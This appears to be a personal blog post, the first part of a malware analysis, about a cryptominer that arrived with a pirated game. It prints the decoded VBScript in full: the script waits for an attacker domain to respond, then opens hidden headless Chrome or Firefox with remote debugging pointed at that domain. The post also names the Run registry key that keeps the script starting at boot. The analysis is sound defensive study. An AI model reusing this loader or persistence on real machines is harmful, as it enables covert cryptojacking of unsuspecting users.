---
title: "Analysis of a Crypto Miner Part 1"
date: 2021-02-14
categories: 
  - "assembly-x86-32bit"
  - "malware"
  - "malware-analysis"
tags: 
  - "analysis"
  - "basic"
  - "chrome"
  - "crypto"
  - "cryptography"
  - "firefox"
  - "javascript"
  - "miner"
  - "registry"
  - "script"
  - "vbe"
  - "vbs"
  - "visual"
  - "visual-basic-script"
cover:
  image: "images/notworkingpopup.png"
---

After some career related chat with [@0xf0x\_](https://twitter.com/0xf0x_), who by the way is an amazing person and has a great Malware Analysis Series on his [youtube channel](https://www.youtube.com/c/0xf0x), I decided to jump into malware analysis. This blog exists because of that decision and because I ignored my own rule of not getting games from shady places.

I downloaded Hearts of Iron 4 from oceanofgames and was aware that It might infect my system but went on to install it and to be honest I enjoyed the game a lot. Just as I was Going to shutdown my windows system, I opened task manager and looked into the startup tab. What do we have here? A windows update startup process? That doesn't seem right! Immediately opened the file location and it was a ".vbe" script. But what is a vbe script? I know vbs (Visual Basic Script) but am unaware of vbe.

<figure>

![](images/malfileinlocation-1.png)

<figcaption>

Malicious VBE Script

</figcaption>

</figure>

After some google search I realised that vbe is just an **encoded vbs** so probably Visual Basic Encoded? And no, it isn't a custom encoding scheme, back in the day when Visual Basic scripts were popular they were used everywhere, from large software to serving ASP web pages and as is the case with scripts, their contents were visible, to prevent theft of Intellectual Property microsoft decided to use an encoding scheme(_Bad Decision! Encoding is NOT Encryption and is reversible without the need of secret keys etc_) and vbe was born.

I started by submitting the vbe to Virustotal and the results were less than delightful, As only 17/60 Anti Viruses detected it as malicious and obviously Microsoft Defender did not. I was now even more Curious as the VBE appears to be succeeding at AV Evasion.

After some googling I found a [github repo](https://github.com/DidierStevens/DidierStevensSuite/blob/master/decode-vbe.py) with a python script for decoding vbe into readable Visual Basic. Downloaded it, ran it and boom, the code was readable and interesting. As you can see It is fairly self explanatory(I added these comments later):

```
'Comments in VBS start with an apostrophe
'on Error Resume Next Simply means If one line gives error, move to next 
on Error Resume Next
'Sub denotes a subroutine/function here named Pause with a input parameter NSeconds
Sub Pause(NSeconds)
'Tells the script to sleep for NSeconds*3000 seconds
Wscript.Sleep(NSeconds*3000)
'That's all this function does
End Sub

'This is the actual starting point
'Defines a variable visualcpp
Dim visualcpp
'Sets it as a shell object which has the ability to run windows processes
Set visualcpp = CreateObject("WScript.Shell")
'Declare a counter and set it True
counter = True
'While the counter is true ping the site 
While counter = True
website = "www.google.com.513682206471761.windows-display-service.com"
checkstring = "ping -n 1 -w 300 " & website
status = visualcpp.Run(checkstring, 0 , True)
'If status 0 ie. the site is up
If status = 0 Then
'set counter to false which will end the loop
counter = False
Else
'If site not up, sleep for 21*3000 seconds
Pause(21)
End If
Wend
'set a variable returncodestatus = 1
returncodestatus = "1"
'try to run chrome in headless mode with remote debugging on port 9222
returncodestatus = visualcpp.run("chrome --headless --disable-gpu --remote-debugging-port=9222 http://www.google.com.513682206471761.windows-display-service.com",0,false)
'If chrome didn't run then try firefox 
if returncodestatus <> 0 then
returncodestatus=visualcpp.run("firefox -no-remote -CreateProfile user",0,false)
returncodestatus=visualcpp.run("firefox -no-remote -headless -new-instance -P ""user"" --start-debugger-server ws:6000 http://www.google.com.513682206471761.windows-display-service.com",0,false)
```

**TLDR: The script starts, check If http://www.google.com.513682206471761.windows-display-service.com is up, If yes starts chrome or firefox in headless mode with remote debugging on.**

Lets talk about Headless mode and Remote debugging! **Headless Mode basically means with no GUI window**. This means something started in headless mode would not be visible to the user. Headless mode is used for automated testing. Remote debugging is required to monitor and control the headless chrome version. You can get more Info [here](https://developers.google.com/web/updates/2017/04/headless-chrome).

All we have seen till now is an attempt to start chrome/firefox without our consent which is malicious but not interesting. Lets see how this sample manages to be interesting.

The site **http://www.google.com.513682206471761.windows-display-service.com/** appears completely normal other than the fact that its domain name has google and windows update in it. Weird mix I'd say. The developer tried to keep people from peeking at the sources(By blocking right clicks and keyboard shortcuts to source page and inspect element tabs) so there must be something interesting in there, On my analysis VM I opened the site in firefox so web developer menu made opening source easy.

<figure>

![](images/googlewindowsupdatesitefront.png)

<figcaption>

http://www.google.com.513682206471761.windows-display-service.com

</figcaption>

</figure>

The Source had lots of Javascript functions for blocking key combinations and mouse clicks that but the most interesting one was a Javascript function that embedded an iframe If and only If the connection was using non HTTP/HTTPS protocols, the code is shown below.

<figure>

![](images/jsredirectcode.png)

<figcaption>

Javascript Conditional Redirection code

</figcaption>

</figure>

According to this, If the browser window is not using https then embed an iframe in the current document, the source of iframe is **http://www.<large randomly generated number>.best-system-tools.com/**. I wanted to see where my browser was getting the iframe from so I connected to the headless Chrome using a normal chrome instance just by going to **localhost:9222**, There in the script section of the page I saw the address as seen below.

<figure>

![](images/chromedevtoolsshowurl.png)

<figcaption>

Accessing Headless Chrome via REmote Debugging port

</figcaption>

</figure>

The source of iFrame **http://www.9654346540506211.best-system-tools.com/** takes us to a page that is empty and just serves a js which is obfuscated, indicating it may contain useful information like wallet address etc.

<figure>

![](images/systemtoolssource.png)

<figcaption>

Source for 2nd Domain in the chain

</figcaption>

</figure>

I downloaded The JS file and I located a decryption/decoding routine for their implementation of a bit complicated character juggling algorithm used to obfuscate the actual script.

<figure>

![](images/firstdecryptionroutineofsomejs.png)

<figcaption>

Decoding Routine for De-obfuscating code at runtime

</figcaption>

</figure>

I don't know javascript, this is probably the first time I have looked at a JS file for more than 15minutes so things were going slow. Just to get away from JS for some time I asked myself "But How does it start every boot?" answer to which came to me after almost 20 minutes of looking through every "Run at Boot" mechanism I knew be it the Startup folder, the Task Scheduler or maybe a Service. Finaly, I found a Registry Key **Computer\\HKEY\_CURRENT\_USER\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Windows Updates Service** pointing to the script's location and causing the "Run at Boot" effect.

<figure>

![](images/6runregistrykey.png)

<figcaption>

Registry Key Responsible for Script Startup

</figcaption>

</figure>

This Got me thinking "But What dropped it here? What created the registry entry?" Because I want to avoid Javascript, I will be focusing on this question first! Next Post will have detail regarding what brought it here! Also, I did not remove the VBE file from its location from my windows, just Zeroed some of its sections and now it errors out on every boot Showing me an error regarding the same.
